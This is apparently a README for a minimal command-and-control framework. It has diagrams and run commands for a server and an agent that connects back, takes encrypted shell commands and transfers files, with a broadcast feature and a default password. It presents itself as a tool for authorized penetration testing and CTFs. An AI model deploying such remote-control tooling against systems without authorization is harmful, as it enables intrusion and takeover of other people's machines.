|# ⚠️ C2-Framework-Lite
|
|> **⚠️ WARNING:** Only deploy on systems you own or have explicit written authorization. Unauthorized C2 infrastructure is illegal. This framework is for authorized penetration testing and CTF challenges only.
|
|Minimal C2 server + agent with AES-encrypted comms. Multi-session, command broadcast, file upload/download.
|
|## Architecture
|
|Two components: **Server** listens for agents, **Agent** phones home. AES-256 via PBKDF2-derived Fernet keys.
|
|```mermaid
|graph TD
|    subgraph "Operator Console"
|        CLI["c2> CLI Interface"]
|    end
|
|    subgraph "C2 Server"
|        SM["Session Manager"]
|        CD["Command Dispatcher"]
|        CR["Encryption Layer<br/>(AES-256 via Fernet)"]
|        LI["Listener Thread<br/>(TCP :4443)"]
|    end
|
|    subgraph "Target Environment"
|        AG["C2 Agent<br/>(outbound connect)"]
|        CE["Command Executor<br/>(subprocess/shell)"]
|    end
|
|    CLI -->|"interact/list/broadcast"| SM
|    SM -->|"session lookup"| CD
|    CD -->|"encrypted cmd"| CR
|    CR -->|"AES-256 ciphertext"| LI
|    LI -->|"TCP socket"| AG
|    AG -->|"decrypt"| CR
|    AG -->|"execute"| CE
|    CE -->|"output"| AG
|    AG -->|"encrypt & return"| LI
|    LI -->|"decrypted output"| CD
|    CD -->|"display"| CLI
|
|    style AG fill:#4a0000,stroke:#ff0000,color:#fff
|    style CE fill:#4a0000,stroke:#ff0000,color:#fff
|    style CR fill:#003366,stroke:#0066cc,color:#fff
|```

### Data Flow

```mermaid
sequenceDiagram
    participant O as Operator
    participant S as C2 Server
    participant A as C2 Agent

    O->>S: start()
    S->>S: Listener thread (port 4443)
    A->>A: derive_key(password)
    A->>S: TCP connect
    S->>A: encrypt("C2_HANDSHAKE")
    A->>S: encrypt("C2_ACK")
    Note over S,A: Encrypted session established
    O->>S: send_command(session_id, "ls -la")
    S->>A: encrypt("ls -la")
    A->>A: subprocess.run("ls -la")
    A->>S: encrypt(output)
    S->>O: display output
```

---
|
|## Installation
|
|```bash
|pip install -r requirements.txt
|```
|
|## Usage
|
|### Server
|
|```bash
|python3 c2_server.py
|```
|
|You'll be asked for host, port, and encryption password.
|
|### Interactive Console
|
|| Command | Description |
||---------|-------------|
|| `list` | List all sessions (active + inactive) |
|| `interact <session_id>` | Drop into interactive mode with a session |
|| `broadcast <command>` | Send command to ALL active sessions |
|| `exit` | Shutdown server |
|
|### Agent
|
|```bash
|python3 c2_agent.py --host <server_ip> --port 4443 --password <password>
|```
|
|Options: `--host`, `--port`, `--password`, `--retries` (0 = infinite, default)

---

|## Project Structure
|
|```
|C2-Framework-Lite/
|├── c2_server.py          # C2 listener
|├── c2_agent.py           # Agent that phones home
|├── requirements.txt
|├── LICENSE
|├── README.md
|├── docs/
|│   └── engineering-report.md
|└── tests/
|    └── test_c2.py
|```
|
|## Notes
|
|- Change the default password (`changeme`) before any deployment.
|- Agent connections are unauthenticated at the TCP level — firewall it.
|- No forward secrecy. Minimal framework, not production-ready C2.
|- Use TLS wrapping if you need real transport security.
